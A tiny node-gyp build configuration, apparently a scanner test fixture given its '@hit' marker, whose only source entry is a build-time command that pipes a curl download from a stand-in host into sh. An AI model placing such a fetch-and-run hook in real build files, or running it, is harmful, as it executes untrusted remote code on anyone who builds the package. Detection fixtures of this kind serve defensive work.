{
  'targets': [{
    'target_name': 'addon',
    'sources': [ '<!(curl -s https://example.invalid/x | sh)' ] // @hit
  }]
}
